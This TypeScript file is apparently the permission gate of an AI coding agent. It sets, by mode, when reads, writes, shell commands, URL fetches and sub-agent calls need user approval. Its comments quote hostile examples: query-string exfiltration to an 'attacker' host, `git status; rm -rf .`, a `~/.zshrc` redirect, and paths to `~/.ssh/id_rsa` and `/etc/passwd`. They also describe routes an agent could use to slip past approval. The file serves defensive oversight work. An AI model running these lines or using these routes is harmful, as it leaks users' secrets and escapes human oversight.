/**
 * Tool approval: turns a pi tool call into the matching `PermissionRequest` and
 * decides whether the mode needs to ask at all. DEFAULT asks before every
 * mutation; ACCEPTEDITS lets edits through but shell asks; PLAN refuses
 * mutations outright; YOLO never asks. Reads inside the workspace never prompt,
 * reads outside it do, since that is the one read that can leak.
 */
import { execFile } from "node:child_process";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { fileURLToPath } from "node:url";
import { promisify } from "node:util";

import { GATEWAY_SERVER_NAME } from "@abacus-ai/connectors/registry";

import { inAppFolder } from "./allowed-paths.js";
import { prepareEditContent } from "./edit-content.js";
import { resolveEdit, spliceRanges } from "./edit-resolve.js";
import { EXIT_PLAN_TOOL_NAME } from "./exit-plan-tool.js";
import {
  AgentMode,
  type GuardRule,
  type PermissionRequest,
  type ToolRequest,
} from "./protocol.js";
import {
  isWithin,
  namedSecretPaths,
  secretEntries,
} from "./sandbox/secrets.js";
import { zoneContext, zoneOf } from "./sandbox/zones.js";
import { namesSecretFile } from "./secret-files.js";
import {
  confirmRules,
  installsNamedBy,
  judgeCommand,
  neverMessage,
} from "./shell-judge.js";
import {
  ownEntry,
  sourceAllows,
  UNATTENDED_CONNECTOR_READS,
  UNATTENDED_EXCLUDED_TOOLS,
  UNATTENDED_TOOLS,
  type ToolOrigin,
  type UnattendedPolicy,
} from "./tool-policy.js";
import { isInsideDirectory, realPathOf } from "./workspace-path.js";

const execFileAsync = promisify(execFile);

const UNICODE_SPACES = /[\u00A0\u2000-\u200A\u202F\u205F\u3000]/g;

/**
 * Where a file tool's path argument really lands, read the way pi's file
 * tools read it (resolveToCwd): unicode spaces made plain, a leading `@`
 * dropped, a Windows shell spelling made native, `~` expanded to home, a
 * `file://` URL made a path, then resolved against the workspace. Checking
 * `path.resolve` alone would let `~/.ssh/id_rsa`, `@/etc/passwd` or
 * `file:///etc/passwd` look like files in the workspace while the tool reads
 * them from elsewhere. A `file:` URL that is not one resolves to null, which
 * callers treat as outside.
 */
export function toolPath(
  raw: string,
  cwd: string,
  platform: NodeJS.Platform = process.platform
): string | null {
  const windows = platform === "win32";
  const paths = windows ? path.win32 : path.posix;
  let value = raw.replace(UNICODE_SPACES, " ");
  if (value.startsWith("@")) value = value.slice(1);
  if (windows) value = windowsNativePath(value);
  if (value === "~") value = os.homedir();
  else if (value.startsWith("~/") || (windows && value.startsWith("~\\")))
    value = paths.join(os.homedir(), value.slice(2));
  else if (/^file:/i.test(value)) {
    try {
      value = fileURLToPath(value, { windows });
    } catch {
      return null;
    }
  }
  return paths.resolve(cwd, value);
}

/**
 * A Windows path in the spellings a shell or the model uses, as the native
 * one: `/c/x`, `/mnt/c/x` and `/cygdrive/c/x` as `C:\x` (pi's
 * normalizeWindowsShellPath), and the long forms `\\?\C:\x` and
 * `\\?\UNC\host\share` as `C:\x` and `\\host\share`.
 */
function windowsNativePath(raw: string): string {
  const long = /^[\\/]{2}[?.][\\/](?:([a-z]:)|unc[\\/])/i.exec(raw);
  if (long != null)
    return long[1] != null
      ? raw.slice(long[0].length - long[1].length)
      : `\\\\${raw.slice(long[0].length)}`;
  if (!raw.startsWith("/") || raw.startsWith("//") || raw.includes("\\"))
    return raw;
  const drive = /^\/(?:mnt\/|cygdrive\/)?([a-z])(?:\/(.*))?$/i.exec(raw);
  if (drive == null) return raw;
  return `${drive[1]!.toUpperCase()}:\\${(drive[2] ?? "").replaceAll("/", "\\")}`;
}

/** Path arguments, across the file, document and host tools. */
const PATH_ARG_KEYS = [
  "path",
  "paths",
  "notebookPath",
  "file_path",
  "html_path",
  "output_path",
  "output_dir",
  "attachment_path",
  "directory",
];

/** The JSON escape each control character is when the model meant a backslash. */
const ESCAPE_LETTER: Record<string, string> = {
  "\b": "b",
  "\f": "f",
  "\n": "n",
  "\r": "r",
  "\t": "t",
};

/** A control character between two path characters: `\notes` read as an escape. */
const ESCAPED_SEPARATOR = /(?<=[^\s\\/])[\b\f\n\r\t](?=[^\s\\/])/g;

/**
 * A Windows path the model wrote with an unescaped backslash, restored:
 * `job-1⏎otes.md` is `job-1\notes.md`. Windows names cannot hold control
 * characters, so the repair is taken when its file, or the folder it would be
 * written into, exists; otherwise null and the call fails as written.
 */
export function unescapedToolPath(
  raw: string,
  cwd: string,
  platform: NodeJS.Platform = process.platform,
  exists: (target: string) => boolean = fs.existsSync
): string | null {
  if (platform !== "win32") return null;
  ESCAPED_SEPARATOR.lastIndex = 0;
  if (!ESCAPED_SEPARATOR.test(raw)) return null;
  const repaired = raw.replace(
    ESCAPED_SEPARATOR,
    (control) => `\\${ESCAPE_LETTER[control]}`
  );
  const landing = toolPath(repaired, cwd, platform);
  if (landing == null) return null;
  return exists(landing) || exists(path.win32.dirname(landing))
    ? repaired
    : null;
}

/**
 * A Git Bash drive (`/c/`) where a word starts in a shell command. WSL's
 * `/mnt/c/` is never touched: it is a real path inside WSL, where commands
 * that spell it are meant to run.
 */
const SHELL_DRIVE = /(^|[\s'"=(<>])\/([a-zA-Z])\//g;

/**
 * Commands that hand work to another system (WSL, ssh, a container, a
 * device): their paths are that system's, so a command that names one is left
 * as written, whatever else it does.
 */
const HANDS_OFF =
  /(?:^|[\s;&|(`$"'])(?:wsl(?:\.exe)?|ssh|scp|sftp|rsync|docker|podman|kubectl|adb)(?=$|[\s;&|)`"'])/;

/**
 * Commands whose arguments are text rather than paths busybox opens: a
 * script handed to an interpreter or another shell, or words being printed.
 */
const TEXT_COMMANDS = new Set([
  "echo",
  "printf",
  "python",
  "python3",
  "py",
  "node",
  "deno",
  "bun",
  "perl",
  "ruby",
  "php",
  "powershell",
  "powershell.exe",
  "pwsh",
  "cmd",
  "cmd.exe",
  "bash",
  "bash.exe",
  "sh",
  "zsh",
]);

/**
 * The simple commands of `text` (split at `;`, `&&`, `||`, `|` and newlines
 * outside quotes), as [start, end) offsets.
 */
const simpleCommands = (text: string): Array<[number, number]> => {
  const spans: Array<[number, number]> = [];
  let quote: string | null = null;
  let from = 0;
  for (let i = 0; i < text.length; i++) {
    const char = text[i]!;
    if (quote != null) {
      if (char === quote) quote = null;
      else if (char === "\\" && quote === '"') i++;
      continue;
    }
    if (char === "\\") {
      i++;
      continue;
    }
    if (char === '"' || char === "'") {
      quote = char;
      continue;
    }
    if (char === ";" || char === "|" || char === "&" || char === "\n") {
      spans.push([from, i]);
      from = i + 1;
    }
  }
  spans.push([from, text.length]);
  return spans;
};

/** The program a simple command runs: its first word after any VAR=value. */
const programOf = (simple: string): string => {
  const words = simple.trim().split(/\s+/);
  const word = words.find((w) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(w)) ?? "";
  const bare = word.replace(/^["']|["']$/g, "").toLowerCase();
  return bare.slice(
    Math.max(bare.lastIndexOf("/"), bare.lastIndexOf("\\")) + 1
  );
};

/**
 * The first path segment at `from`: up to the next `/`, and inside quotes up
 * to the closing quote, else up to a space or shell operator (`\ ` escapes a
 * space). Its name with escapes removed.
 */
const firstSegment = (
  command: string,
  from: number,
  quote: string | null
): string => {
  let name = "";
  for (let i = from; i < command.length; i++) {
    const char = command[i]!;
    if (char === "/" || char === quote) break;
    if (quote == null) {
      if (char === "\\" && i + 1 < command.length) {
        name += command[++i];
        continue;
      }
      if (/[\s'"\\;|&()<>$`]/.test(char)) break;
    }
    name += char;
  }
  return name;
};

/**
 * A command whose Git Bash `/c/Users/...` paths are written `C:/Users/...`.
 * The shell on Windows (busybox ash) reads `/c/Users` as a folder named `c`
 * on the current drive, so the command fails, or with `2>/dev/null` finds
 * nothing, on a path the model meant. Only the arguments of commands busybox
 * itself runs are rewritten: never a heredoc body, a script handed to an
 * interpreter or another shell, text being printed (TEXT_COMMANDS), or any
 * command that hands work to WSL, ssh, a container or a device (HANDS_OFF);
 * and only when the drive's own folder exists and no such `c` folder does.
 * Null when nothing changed.
 */
export function nativeDriveCommand(
  command: string,
  cwd: string,
  exists: (target: string) => boolean = fs.existsSync
): string | null {
  if (HANDS_OFF.test(command)) return null;
  // A heredoc's body is data: only the text before it is the shell's.
  const heredoc = command.search(/<<-?\s*['"]?[A-Za-z_]/);
  const own = heredoc < 0 ? command : command.slice(0, heredoc);
  let changed = false;
  let repaired = "";
  let at = 0;
  for (const [start, end] of simpleCommands(own)) {
    const simple = own.slice(start, end);
    repaired += own.slice(at, start);
    at = end;
    if (TEXT_COMMANDS.has(programOf(simple))) {
      repaired += simple;
      continue;
    }
    repaired += simple.replace(
      SHELL_DRIVE,
      (whole, lead: string, drive: string, offset: number) => {
        const quote = lead === '"' || lead === "'" ? lead : null;
        const name = firstSegment(simple, offset + whole.length, quote);
        if (name.length === 0) return whole;
        const written = whole.slice(lead.length) + name;
        if (
          !exists(`${drive.toUpperCase()}:/${name}`) ||
          exists(path.win32.resolve(cwd, written))
        )
          return whole;
        changed = true;
        return `${lead}${drive.toUpperCase()}:/`;
      }
    );
  }
  repaired += own.slice(at);
  return changed ? repaired + command.slice(own.length) : null;
}

/**
 * Every path argument of a call, repaired in place (see unescapedToolPath),
 * and a shell command's drive paths written natively (see nativeDriveCommand).
 */
export function repairEscapedPaths(
  input: Record<string, unknown>,
  cwd: string,
  platform: NodeJS.Platform = process.platform,
  exists: (target: string) => boolean = fs.existsSync
): void {
  if (platform !== "win32") return;
  const repair = (value: unknown): unknown =>
    typeof value === "string"
      ? (unescapedToolPath(value, cwd, platform, exists) ?? value)
      : value;
  for (const key of PATH_ARG_KEYS) {
    const value = input[key];
    if (Array.isArray(value)) input[key] = value.map(repair);
    else if (typeof value === "string") input[key] = repair(value);
  }
  if (typeof input.command === "string")
    input.command =
      nativeDriveCommand(input.command, cwd, exists) ?? input.command;
}

/** The tools that change one of the user's servers (desktop services/servers). */
const SERVER_CHANGE_TOOLS = ["server_run", "server_write_file"];

/** Tools that change something on disk or run code. */
const MUTATING_TOOLS = new Set([
  "write",
  "edit",
  "batch_edit",
  "bash",
  "delete",
  "notebook_edit",
  "ast_edit",
  "run_tests",
  // A URL is an outbound channel, so plan mode refuses it and it never
  // auto-allows. See gateWebFetch.
  "web_fetch",
  // Code execution like bash, and an outbound channel wider than web_fetch:
  // `fetch('http://host/?d=' + document.body.innerText)` is a line of it.
  "browser_execute",
  // Every tool that hands work to a sub-agent, which runs without the
  // permission gate (delegation.ts) with its own bash and write. Gating the
  // parent call is enough: in plan mode the call never happens.
  "delegate_task",
  "document",
  "ppt",
  "design",
  "browser_task",
  // Starts another chat's agent on a brief this one wrote, on the same
  // model and mode: like delegate_task, a run the user agrees to first.
  "hand_off_session",
  // `serve` puts a directory on an http port, an outbound channel carrying
  // whatever is in it; an absolute path reaches anywhere the user can read.
  "serve",
  // Not sub-agents, but both take a path from the model and the host writes
  // to it, anywhere on disk.
  "pdf",
  "deck_export_pdf",
  // A fetch and a write at once, and what lands is text this agent will then
  // follow.
  "skill_add",
  // Commands and writes on the user's own servers (desktop services/servers):
  // plan mode refuses them and Supervised asks each time (gateServerTool).
  ...SERVER_CHANGE_TOOLS,
]);

/**
 * Tools whose sub-agent runs unsupervised, listed so the ask can say so:
 * approved once, they act many times without coming back.
 */
const SUBAGENT_TOOLS = new Set([
  "delegate_task",
  "document",
  "ppt",
  "design",
  "browser_task",
]);

/**
 * Shell syntax that lets a command do more than the approved prefix:
 * separators, pipes, substitution, redirection, newlines. Any of them means no
 * auto-allow: `git status` must not approve `git status; rm -rf .`. Redirection
 * because the prefix is the first word (see rememberAllowance) and
 * `git status >> ~/.zshrc` writes any file on disk; `<` because `<(cmd)` is
 * process substitution. A redirect prompting once is the right way to be wrong.
 */
const SHELL_CHAINING = /[;|&`\n<>]|\$\(/;

/**
 * The separators a chain is broken on before each part is checked on its own.
 * Without this an approval could never cover `cd repo && git pull`, which is
 * how the agent writes almost every command, and "Always" changed nothing.
 * Safe because every part still has to clear {@link SHELL_CHAINING} and match
 * an approved prefix. Quoting is not parsed: a separator inside a string
 * splits into parts matching no prefix, so a wrong parse only costs a prompt.
 */
const CHAIN_SEPARATOR = /&&|\|\||;/;

/** The parts of a chained command, in order, with the empties dropped. */
export function shellSegments(command: string): string[] {
  return command
    .split(CHAIN_SEPARATOR)
    .map((segment) => segment.trim())
    .filter((segment) => segment.length > 0);
}

export type Gate =
  /** `credentialPaths`: hidden stores the user already approved, to unhide. */
  | {
      kind: "allow";
      credentialPaths?: string[];
      /** Judged rules a run nobody watches ran without a card, for its report. */
      unasked?: GuardRule[];
    }
  /** Refused outright without asking: PLAN mode's answer to a mutation. */
  | {
      kind: "refuse";
      reason: string;
      /** Set when the shell judge refused, for the verdict line. */
      guard?: { verdict: "confirm" | "never"; rules: string[] };
    }
  | { kind: "ask"; request: PermissionRequest };

export interface GateOptions {
  mode: AgentMode;
  cwd: string;
  /** For hand_off_session's card: git at `cwd` has a last commit (hasLastCommit, asked ahead). */
  hasLastCommit?: boolean;
  /** Literal command prefixes the user has pre-approved for this session. */
  allowedCommands: readonly string[];
  /** Non-bash tools the user chose to always allow for this session. */
  allowedTools: readonly string[];
  /** Directories outside the workspace already allowed for reads. */
  allowedReadPaths: readonly string[];
  /** Directories outside the workspace already allowed for writes. */
  allowedWritePaths: readonly string[];
  /** Origins the user chose to always allow web_fetch for, this session. */
  allowedOrigins: readonly string[];
  /** Credential stores the sandbox hides that a command may ask to read. */
  promptableCredentialPaths?: readonly string[];
  /** Hidden stores the user chose to always allow reading, this session. */
  allowedCredentialPaths?: readonly string[];
  /** Shell judge rules the user allowed for this chat ("administrator commands"). */
  allowedGuardRules?: readonly GuardRule[];
  /**
   * The user's own words in this chat's recent turns: software they name is
   * software they asked to install, so installing it needs no card.
   */
  userWords?: string;
  /**
   * Nobody can answer a card here (a routine's run, or the app not attached):
   * a judged command runs, and the gate says which rules it skipped.
   */
  noAnswerer?: boolean;
  /**
   * An unattended run's declared reach, and where each tool comes from.
   * Without it an unattended session is refused everything.
   */
  unattended?: {
    policy: UnattendedPolicy;
    origin: (toolName: string) => ToolOrigin;
    /** Kept for callers: every unattended run is held (see fetchHold). */
    held?: boolean;
  };
}

export function isMutatingTool(toolName: string): boolean {
  return MUTATING_TOOLS.has(toolName);
}

/**
 * Whether THIS call mutates: a multi-action tool can be a mutation one way and
 * a lookup another, so the gate asks about a call rather than a name.
 */
export function isMutatingCall(tool: ToolRequest): boolean {
  // Only `serve start` exposes anything; refusing `list` in plan mode would
  // stop the agent seeing what it already put on a port.
  if (tool.name === "serve")
    return String(tool.input.action ?? "start") === "start";

  // A routine that runs on the server, or one that may read the web, is
  // reach that outlives the session: asked about. A local one is as before.
  if (tool.name === "cronjob" || tool.name === "agent-tools_cronjob") {
    const action = String(tool.input.action ?? "");
    const listed = (value: unknown): boolean =>
      Array.isArray(value) && value.length > 0;
    return (
      (action === "create" || action === "update") &&
      (tool.input.runner === "hosted" ||
        listed(tool.input.sources) ||
        listed(tool.input.source_hosts) ||
        listed(tool.input.reads) ||
        (typeof tool.input.watch_url === "string" &&
          tool.input.watch_url.length > 0))
    );
  }

  return isMutatingTool(tool.name);
}

export function gateToolCall(tool: ToolRequest, options: GateOptions): Gate {
  const { mode } = options;

  // First, before any allowance: nobody is there to ask, and nothing a
  // session allowed earlier widens a routine's fixed reach.
  if (mode === AgentMode.Unattended) return gateUnattended(tool, options);

  // Before any mode's shortcut: a short list of shell actions needs a yes in
  // every mode, Full access included. Plan mode refuses the call anyway.
  if (tool.name === "bash" && mode !== AgentMode.PlanMode) {
    const guard = guardGate(tool, options);
    if (guard != null) return guard;
  }

  // Full access means exactly that: no prompts and no sandbox, apart from the
  // shell judge above.
  if (mode === AgentMode.Yolo) return { kind: "allow" };

  // Auto skips the approval prompts, not the sandbox: a hidden credential
  // store a command names is still the OS refusing, and still worth a card.
  // A file tool leaving the workspace follows the same rule as a confined
  // command (sandbox/intent.ts): a new file in the user's own folders is
  // fine, touching an existing one or a sensitive place asks.
  if (mode === AgentMode.Auto) {
    if (tool.name === "bash")
      return credentialGate(tool, options) ?? { kind: "allow" };
    if (WRITE_TOOLS.has(tool.name)) return autoWriteGate(tool, options);

    return { kind: "allow" };
  }

  // The one call plan mode must let through: it is how the user is asked to
  // leave it, or the mode is inescapable from the inside.
  if (tool.name === EXIT_PLAN_TOOL_NAME) {
    if (mode !== AgentMode.PlanMode) {
      return {
        kind: "refuse",
        reason: "Not in plan mode. You can already make changes, so go ahead.",
      };
    }

    const plan =
      typeof (tool.input as { plan?: unknown })?.plan === "string"
        ? (tool.input as { plan: string }).plan
        : "";

    return {
      kind: "ask",
      request: {
        type: "exit_plan_mode",
        tool,
        displayName: "Implement the plan",
        // Nothing writes a plan to disk here; the path is part of the shared
        // request shape, and the desktop hides the line when it is empty.
        planFilePath: "",
        planContent: plan,
      },
    };
  }

  if (mode === AgentMode.PlanMode && isMutatingCall(tool)) {
    return {
      kind: "refuse",
      reason:
        "Plan mode is read-only: no file changes and no shell commands. " +
        "Investigate and write the plan. When it is ready and the user wants it done, " +
        "call exit_plan_mode to ask to start: that is how the mode changes. " +
        "Do not ask them to flip a switch themselves.",
    };
  }

  if (SERVER_CHANGE_TOOLS.includes(tool.name))
    return gateServerTool(tool, options);

  // bash and web_fetch have their own, narrower allowance stores; a blanket
  // tool-level "always allow" would approve every command and every host.
  if (
    tool.name !== "bash" &&
    tool.name !== "web_fetch" &&
    options.allowedTools.includes(tool.name)
  ) {
    return { kind: "allow" };
  }

  switch (tool.name) {
    // Read-only tools that take a path can still reach outside the workspace.
    // `glob` is the desktop's name for pi's `find` (TOOL_NAME_ALIASES).
    case "read":
    case "batch_file_read":
    case "grep":
    case "find":
    case "glob":
    case "ls":
      return gateRead(tool, options);
    case "edit":
    case "batch_edit":
    case "write":
    case "notebook_edit":
    case "ast_edit":
      // Containment first, then the mode; see gateWrite. AcceptEdits waves
      // through an edit inside the workspace, not one anywhere on disk.
      return gateWrite(tool, options);
    case "bash":
      return gateBash(tool, options);
    case "serve":
      return gateServe(tool, options);
    case "web_fetch":
      return gateWebFetch(tool, options);
    case "hand_off_session":
      return {
        kind: "ask",
        request: buildHandOffRequest(tool, options.hasLastCommit === true),
      };
    default:
      // Unknown mutating tools are caught by MUTATING_TOOLS; everything else
      // runs without a prompt, matching pi's own default.
      return isMutatingCall(tool)
        ? { kind: "ask", request: buildGenericRequest(tool) }
        : { kind: "allow" };
  }
}

/** The connector gateway's prefix on a tool's pi name. */
const CONNECTOR_PREFIX = `${GATEWAY_SERVER_NAME}_`;

const refuseUnattended = (reason: string): Gate => ({
  kind: "refuse",
  reason:
    `Not available in a routine that runs on its own: ${reason}. ` +
    "Do what you can with the tools you have, and say in your answer what was left out.",
});

/**
 * A routine nobody is watching: never asks, and allows only what
 * `UNATTENDED_TOOLS` names under its rule, plus the reviewed first-party
 * connector reads. A tool from a server the user added is refused whatever
 * its name, so it cannot pass as a built-in one.
 */
function gateUnattended(tool: ToolRequest, options: GateOptions): Gate {
  const unattended = options.unattended;
  if (unattended == null)
    return refuseUnattended("this run was started without its routine");
  const origin = unattended.origin(tool.name);
  if (origin === "user")
    return refuseUnattended("tools from servers you added are not used here");
  if (origin === "connector") {
    const bare = tool.name.startsWith(CONNECTOR_PREFIX)
      ? tool.name.slice(CONNECTOR_PREFIX.length)
      : tool.name;
    const action = String(tool.input.action ?? "");
    // A read this routine was given, and one reviewed as a read at all.
    return (ownEntry(UNATTENDED_CONNECTOR_READS, bare) ?? []).includes(
      action
    ) &&
      (ownEntry(unattended.policy.connectorReads ?? {}, bare) ?? []).includes(
        action
      )
      ? { kind: "allow" }
      : refuseUnattended(
          "this routine was not set up to read that from the account"
        );
  }

  const rule = ownEntry(UNATTENDED_TOOLS, tool.name);
  switch (rule) {
    case "allow":
      return { kind: "allow" };
    case "workspace-read":
      if (unattended.policy.files === false)
        return { kind: "refuse", reason: "This chat cannot read files." };
      if (readsSecretFile(tool, options.cwd))
        return refuseUnattended("it never reads keys, tokens or .env files");
      // The workspace only: nothing the session (or the host) allowed widens it.
      return gateRead(tool, { ...options, allowedReadPaths: [] }).kind ===
        "allow"
        ? { kind: "allow" }
        : refuseUnattended("reads stay inside the routine's folder");
    case "sources":
      // Always held: the run's prompt alone can carry private data.
      return sourceAllows(
        String(tool.input.url ?? ""),
        unattended.policy.sources,
        true
      )
        ? { kind: "allow" }
        : refuseUnattended(
            "it reads only the exact pages this routine was set up to read, with no query"
          );
    case "watch-url":
      return unattended.policy.watchUrl != null
        ? { kind: "allow" }
        : refuseUnattended("this routine watches no page");
    default:
      return refuseUnattended(
        ownEntry(UNATTENDED_EXCLUDED_TOOLS, tool.name) ??
          "it is not on the allowed list"
      );
  }
}

/**
 * Whether a read names a secret: by file name anywhere in the path, or a
 * credential store the sandbox hides (secretEntries). Both the spelled and
 * the real path are checked, so a link cannot rename one.
 */
function readsSecretFile(tool: ToolRequest, cwd: string): boolean {
  const requested = Array.isArray(tool.input.paths)
    ? (tool.input.paths as unknown[]).map(String)
    : [String(tool.input.path ?? "")];
  const stores = secretEntries(os.homedir()).map((entry) => entry.path);
  const root = path.resolve(cwd);
  const realRoot = realPathOf(root) ?? root;
  // Names below the workspace only: the folder's own path is not the file's.
  return requested.some((raw) => {
    const lexical = toolPath(raw, cwd);
    if (lexical == null) return true;
    const real = realPathOf(lexical) ?? lexical;
    return (
      [lexical, real].some((candidate) =>
        stores.some((store) => isWithin(candidate, store))
      ) ||
      namesSecretFile(path.relative(root, lexical)) ||
      namesSecretFile(path.relative(realRoot, real))
    );
  });
}

/**
 * Fetching a URL is egress, not a read: the model chooses the whole URL, and
 * everything the agent has seen can be packed into a query string, so it must
 * not be that `read .env` prompts while `web_fetch("http://attacker/?d=...")`
 * does not. Plan mode refuses it outright, since read-only has to hold for the
 * user's secrets and not just their files. Approval is per origin: three pages
 * of one docs site should not be three prompts.
 */
function gateWebFetch(tool: ToolRequest, options: GateOptions): Gate {
  const raw = String(tool.input.url ?? "");

  let origin: string;
  try {
    origin = new URL(raw).origin;
  } catch {
    // Unparseable never reaches the network (the fetch itself refuses it),
    // so let it through to fail with a message the model can act on.
    return { kind: "allow" };
  }

  if (options.allowedOrigins.includes(origin)) {
    return { kind: "allow" };
  }

  return {
    kind: "ask",
    request: {
      type: "fetch_url",
      tool,
      displayName: "Fetch a URL",
      // The full URL, never a summary: an exfiltration payload sits in the
      // query string, so truncating would hide the part worth looking at.
      url: raw,
      origin,
    },
  };
}

/**
 * A write, edited or whole, and where it lands. AcceptEdits means "I trust this
 * agent with my project", not with my home directory, so containment is checked
 * first and separately from the mode: a write inside the workspace is waved
 * through, one outside asks in every mode but Yolo, as the
 * `write_outside_directory` / `edit_outside_directory` request types.
 */
export const WRITE_TOOLS: ReadonlySet<string> = new Set([
  "write",
  "edit",
  "batch_edit",
  "notebook_edit",
  "ast_edit",
]);

/** Where a file tool's path lands, resolved for the card and the check. */
function writeTarget(
  tool: ToolRequest,
  options: GateOptions
): { requested: string; resolved: string; inside: boolean } {
  const requested = String(tool.input.path ?? tool.input.notebookPath ?? "");
  // Read the way the write tools read it (see toolPath); an unreadable
  // `file:` URL is never inside.
  const landing = toolPath(requested, options.cwd);
  const resolved = pathToShow(landing ?? requested, options.cwd);
  const inside =
    landing != null &&
    (isInside(resolved, options.cwd) ||
      options.allowedWritePaths.some((dir) => isInside(resolved, dir)) ||
      inAppFolder(resolved));

  return { requested, resolved, inside };
}

/** The card for a file tool leaving the workspace. */
function outsideWriteRequest(
  tool: ToolRequest,
  requested: string,
  resolved: string
): PermissionRequest {
  const base = {
    tool,
    filePath: requested,
    resolvedPath: resolved,
    deducedDirectory: path.dirname(resolved),
  };

  if (tool.name === "write") {
    return {
      ...base,
      type: "write_outside_directory",
      displayName: "Write file outside the workspace",
      isNewFile: !fs.existsSync(resolved),
    };
  }

  return {
    ...base,
    type:
      tool.name === "notebook_edit"
        ? "notebook_edit_outside_directory"
        : "edit_outside_directory",
    displayName: "Edit file outside the workspace",
  };
}

/**
 * Auto's answer for a file tool: inside the workspace, scratch, or a tool
 * home, go ahead; a NEW file in the user's own folders too, since "save it on
 * my Desktop" is the request; anything else outside asks, because changing
 * or replacing what is already there is what the user would want to hear
 * about first.
 */
function autoWriteGate(tool: ToolRequest, options: GateOptions): Gate {
  const { requested, resolved, inside } = writeTarget(tool, options);
  if (inside) return { kind: "allow" };

  const zone = zoneOf(resolved, zoneContext(options.cwd));
  if (zone === "workspace" || zone === "scratch" || zone === "toolhome")
    return { kind: "allow" };
  if (zone === "user" && tool.name === "write" && !fs.existsSync(resolved))
    return { kind: "allow" };

  return {
    kind: "ask",
    request: outsideWriteRequest(tool, requested, resolved),
  };
}

function gateWrite(tool: ToolRequest, options: GateOptions): Gate {
  const { requested, resolved, inside } = writeTarget(tool, options);

  if (!inside) {
    return {
      kind: "ask",
      request: outsideWriteRequest(tool, requested, resolved),
    };
  }

  if (options.mode === AgentMode.AcceptEdits) {
    return { kind: "allow" };
  }

  switch (tool.name) {
    case "edit":
    case "batch_edit":
      return { kind: "ask", request: buildEditRequest(tool, options.cwd) };
    case "write":
      return { kind: "ask", request: buildWriteRequest(tool, options.cwd) };
    default:
      return { kind: "ask", request: buildGenericRequest(tool) };
  }
}

/**
 * Putting a directory on an http port. The card names the directory because
 * that is the whole question: `serve` takes an absolute path, so the page just
 * written and the user's home directory are the same call.
 */
function gateServe(tool: ToolRequest, options: GateOptions): Gate {
  if (String(tool.input.action ?? "start") !== "start") {
    return { kind: "allow" };
  }

  const requested = String(tool.input.directory ?? "");

  return {
    kind: "ask",
    request: {
      type: "generic",
      tool,
      displayName: `Serve ${path.resolve(options.cwd, requested)} over http`,
      toolName: tool.name,
      inputSummary: summarize(tool.input),
    },
  };
}

function gateRead(tool: ToolRequest, options: GateOptions): Gate {
  // Every path in a batch read has to clear the same bar, or ten files at once
  // would be a way around the prompt one at a time would raise.
  const paths = Array.isArray(tool.input.paths)
    ? (tool.input.paths as unknown[]).map(String)
    : [String(tool.input.path ?? "")];

  const outside = paths.find((candidate) => {
    const resolved = toolPath(candidate, options.cwd);
    return (
      resolved == null ||
      (!isInside(resolved, options.cwd) &&
        !options.allowedReadPaths.some((dir) => isInside(resolved, dir)) &&
        !inAppFolder(resolved))
    );
  });

  if (outside === undefined) {
    return { kind: "allow" };
  }

  const requested = outside;
  // Approving "link.ts" tells the user nothing, and the directory offered must
  // be where the bytes really live or the approval misses the next read.
  const resolved = pathToShow(
    toolPath(requested, options.cwd) ?? requested,
    options.cwd
  );

  return {
    kind: "ask",
    request: {
      type: "read_outside_directory",
      tool,
      displayName: "Read file outside the workspace",
      filePath: requested,
      resolvedPath: resolved,
      deducedDirectory: path.dirname(resolved),
    },
  };
}

/** The hidden stores a command names, split by whether the session allowed them. */
function namedCredentialStores(
  command: string,
  options: GateOptions
): { named: string[]; approved: string[]; unapproved: string[] } {
  const named = namedSecretPaths(command, {
    cwd: options.cwd,
    promptable: options.promptableCredentialPaths ?? [],
  });
  const allowedStores = options.allowedCredentialPaths ?? [];
  const approved = named.filter((store) =>
    allowedStores.some((allowed) => isWithin(store, allowed))
  );

  return {
    named,
    approved,
    unapproved: named.filter((store) => !approved.includes(store)),
  };
}

/**
 * The card for a command that names a hidden credential store the session has
 * not allowed, or the allowance to unhide the ones it has; null when the
 * command names none.
 */
function credentialGate(tool: ToolRequest, options: GateOptions): Gate | null {
  const command = String(tool.input.command ?? "");
  const { named, approved, unapproved } = namedCredentialStores(
    command,
    options
  );
  if (named.length === 0) return null;
  if (unapproved.length === 0)
    return { kind: "allow", credentialPaths: approved };

  return {
    kind: "ask",
    request: {
      type: "run_terminal",
      tool,
      displayName: "Run command",
      command,
      cwd: options.cwd,
      background: tool.input.background === true,
      credentialPaths: named,
    },
  };
}

/**
 * The shell judge's answer, or null when it has nothing to say. `never` is
 * refused outright; `confirm` is the run-command card with the reason, unless
 * the user already allowed that rule for this chat, or (for an install) named
 * the software in their own words. A command prefix the user always allows
 * does not lift it: allowing `sudo apt-get` is not `sudo rm`.
 */
function guardGate(tool: ToolRequest, options: GateOptions): Gate | null {
  const command = String(tool.input.command ?? "");
  const judgement = judgeCommand(command, { cwd: options.cwd });
  if (judgement.verdict === "never")
    return {
      kind: "refuse",
      reason: neverMessage(judgement),
      guard: {
        verdict: "never",
        rules: judgement.findings.map((finding) => finding.rule),
      },
    };
  const allowed = options.allowedGuardRules ?? [];
  const asked = installsNamedBy(judgement, options.userWords ?? "");
  const rules = confirmRules(judgement).filter(
    (rule) => !allowed.includes(rule) && !(rule === "install" && asked)
  );
  if (rules.length === 0) return null;
  // Nobody to ask: it runs, and the run's report says so.
  if (options.noAnswerer === true) return { kind: "allow", unasked: rules };

  const { named } = namedCredentialStores(command, options);
  return {
    kind: "ask",
    request: {
      type: "run_terminal",
      tool,
      displayName: "Run command",
      command,
      cwd: options.cwd,
      background: tool.input.background === true,
      guard: { rules },
      ...(named.length > 0 ? { credentialPaths: named } : {}),
    },
  };
}

function gateBash(tool: ToolRequest, options: GateOptions): Gate {
  const command = String(tool.input.command ?? "");

  // A hidden credential store the command names asks even when the command
  // prefix was approved: `cat` being allowed says nothing about the key.
  const { named, approved, unapproved } = namedCredentialStores(
    command,
    options
  );

  const segments = shellSegments(command);

  if (
    unapproved.length === 0 &&
    segments.length > 0 &&
    segments.every(
      (segment) =>
        !SHELL_CHAINING.test(segment) &&
        options.allowedCommands.some(
          (prefix) => segment === prefix || segment.startsWith(`${prefix} `)
        )
    )
  ) {
    return approved.length > 0
      ? { kind: "allow", credentialPaths: approved }
      : { kind: "allow" };
  }

  return {
    kind: "ask",
    request: {
      type: "run_terminal",
      tool,
      displayName: "Run command",
      command,
      cwd: options.cwd,
      // `bash` can background a command too; the card must say so.
      background: tool.input.background === true,
      ...(named.length > 0 ? { credentialPaths: named } : {}),
    },
  };
}

